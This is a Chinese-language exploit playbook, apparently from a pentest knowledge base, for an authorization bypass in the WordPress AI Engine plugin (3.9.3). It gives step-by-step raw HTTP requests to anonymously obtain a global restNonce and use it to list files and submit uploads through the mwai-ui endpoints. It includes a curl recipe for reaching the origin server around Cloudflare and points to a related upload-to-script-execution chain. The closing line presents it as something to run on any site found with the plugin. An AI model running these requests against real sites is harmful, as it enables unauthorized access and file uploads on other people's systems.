# WordPress AI Engine：匿名 restNonce 的权限边界测绘（judge + coverage replay）

## 一、结论
- 组件：WordPress + AI Engine（本例 3.9.3，`/wp-content/plugins/ai-engine/readme.txt` 的 `Stable tag:` 判定）。
- 入口：`/help/?rest_route=/mwai/v1/start_session`（子目录实例按实际前缀替换 `/help/`）。
- 事实一：该路由对完全匿名访客返回 `sessionId` + `restNonce`，无需 Cookie/Token。
- 事实二：`restNonce` 是**全局恒定值**（uid=0 计算）：连续 4 次请求 sessionId 每次不同、`restNonce` 恒为同一个 10 位十六进制串；换来源 IP 亦然。因此它不是会话绑定 nonce，任何访客拿到的都是同一把钥匙。
- 事实三：持该 nonce 后的实测边界（285 条首轮 401/403 路由重放，仅 3 条状态变化）：

| 路由 | 无 nonce | 带 nonce | 判定 |
|---|---|---|---|
| POST /mwai-ui/v1/files/list | 401 rest_forbidden | **200** `{"success":true,"data":{"files":[],"total":"0"}}` | 鉴权层被越过 |
| POST /mwai-ui/v1/files/upload | 401 | **400** `Purpose is required.` / 空体 **413** `This file is larger than your site accepts (limit: 1 GB).` | 鉴权层被越过，进到业务校验 |
| POST /mwai-ui/v1/chats/submit | 401 | 403（内容层拒绝） | 未越权 |
| /wp/v2/settings | 401 | 401 | capability 不足 |
| /wp/v2/users?context=edit | 401 | 401 `rest_forbidden_context` | capability 不足 |
| /mwai/v1/get_logs、/mwai/v1/mcp/status | 401 | 401 | 管理面未开 |
| /betterdocs/v1/mcp/health、/wp-abilities/v1/abilities | 401 | 401 | 未开 |
| /elementor-mcp-composer/v1.0.20/mcp-settings | 403 | 403 `You are not allowed to manage Elementor MCP settings` | nonce 被接受、capability 不足 |

- 定性：这是一条**匿名越权访问 AI Engine 用户端文件接口（mwai-ui）**的边界，不是管理员权限绕过。危害面 = 匿名读文件元数据 + 匿名提交上传（后续落盘与同源执行见同组件 file-upload 条目 `wordpress-ai-engine-start-session-anon-restnonce-file-upload`，kb id=1573）。

## 二、前置条件
1. 目标为 WordPress 且装 AI Engine；版本用 `readme.txt` 的 `Stable tag:` 判。
2. 无需账号、Cookie、Authorization。
3. 前置 Cloudflare 会随机 403 并对 multipart POST 拦截 —— 必须回源：`curl --noproxy '*' --resolve <ELB域名>:443:<源站IP> -H 'Host: <域名>'`。源站 IP 从 ELB/ALB 的 DNS 或历史解析取。
4. 手工探测前先确认站点时间窗：nonce 1 小时 TTL，过期重取。

## 三、复现步骤（原文请求）

### 步骤 1：匿名取 nonce
```
POST /help/?rest_route=/mwai/v1/start_session HTTP/1.1
Host: <域名>
Content-Type: application/json

{}
```
回显：
```
HTTP/1.1 200 (88B)
{"success":true,"sessionId":"<32hex>","restNonce":"<10hex>"}
```
判据：无 Cookie 仍 200 且 JSON 含 `restNonce`。

### 步骤 2：证明 nonce 全局恒定
重复步骤 1 四次（可换出口 IP）。判据：`sessionId` 每次不同、`restNonce` 完全一致。若 nonce 随会话变化，本条降级为普通会话 nonce，不构成匿名共享钥匙。

### 步骤 3：阴性基线（无 nonce 必须被拒）
```
POST /help/?rest_route=/mwai-ui/v1/files/list HTTP/1.1
Host: <域名>
Content-Type: application/json

{}
```
回显：`HTTP/1.1 401 (98B) {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}`
若这里直接 200，说明该路由本身就无鉴权，与 nonce 无关，结论要改写。

### 步骤 4：带 nonce 越过鉴权层
```
POST /help/?rest_route=/mwai-ui/v1/files/list HTTP/1.1
Host: <域名>
X-WP-Nonce: <restNonce>
Content-Type: application/json

{}
```
回显：`HTTP/1.1 200 (48B) {"success":true,"data":{"files":[],"total":"0"}}`

### 步骤 5：上传端点已进业务层
```
POST /help/?rest_route=/mwai-ui/v1/files/upload HTTP/1.1
Host: <域名>
X-WP-Nonce: <restNonce>
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="m.txt"
Content-Type: text/plain

ARX_MARK
------x--
```
回显：`HTTP/1.1 400 (34B) {"success":false,"message":"Purpose is required."}`
空体时：`HTTP/1.1 413 "This file is larger than your site accepts (limit: 1 GB)."`
不带 nonce：`401`。
判据：从 401 推进到参数/体积校验 = 权限层通过、业务层接管。补 `purpose`（如 `chatbot`）后可真正落盘（见 kb id=1573 的完整上传判据与三态响应头）。

### 步骤 6：capability 阴性对照（必做）
用同一 nonce 打下列路由，全部应为 401/403：
```
GET /help/?rest_route=/wp/v2/users&context=edit   → 401 rest_forbidden_context
GET /help/?rest_route=/wp/v2/settings            → 401 rest_forbidden
GET /help/?rest_route=/mwai/v1/get_logs          → 401
GET /help/?rest_route=/mwai/v1/mcp/status        → 401
GET /help/?rest_route=/elementor-mcp-composer/v1.0.20/mcp-settings → 403 capability 拒绝
```
只要有一条变成 200 且返回管理员数据，严重度立刻上调，结论改写为垂直越权。

### 步骤 7：覆盖率重放（把"影响面"量化）
1) 首轮不带 nonce 扫一遍路由清单（REST 命名空间枚举 + 常见插件路由 + 站点 JSON 索引），只留 401/403；
2) 带同一 nonce 逐条重放，记录状态码/体积变化；
3) 只登记发生变化的条目。本例 285 条里仅 3 条变化（files/list→200、files/upload→413、chats/submit→403）。
4) 判据：变化条目全部落在同一插件命名空间 → 影响面 = 该插件的用户端接口；跨命名空间大面积变化 → 真正的能力提升，重开定级。

## 四、常见失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + Cloudflare Ray ID 页 | 请求走了 CDN | `--noproxy '*' --resolve <ELB域名>:443:<源站IP> -H 'Host: <域名>'` |
| 401 rest_forbidden（带 nonce 仍 401） | nonce 为空/带错/过期 | 每轮现取步骤 1；别复用别的站点的 nonce |
| 403 rest_cookie_invalid_nonce | 伪造或 nonce 过期（1h） | 重跑步骤 1 |
| start_session 404/401 | 未装 AI Engine 或已修复版本 | 放弃该路径 |
| files/list 无 nonce 就 200 | 该路由本身无鉴权 | 不是本漏洞，重找判据 |
| 上传 413 而非 400 | 空体或边界构造错误 | 加 `purpose` 字段再判 400 |

## 五、关联
- 同组件完整利用链（上传 SVG → 公开 uploads → 同源脚本执行）：kb id=1573 `wordpress-ai-engine-start-session-anon-restnonce-file-upload`。
- 本条为权限边界判据 + 覆盖率测绘方法，抓到任意 WordPress + AI Engine 站点可先跑本条定性，再决定是否走上传链。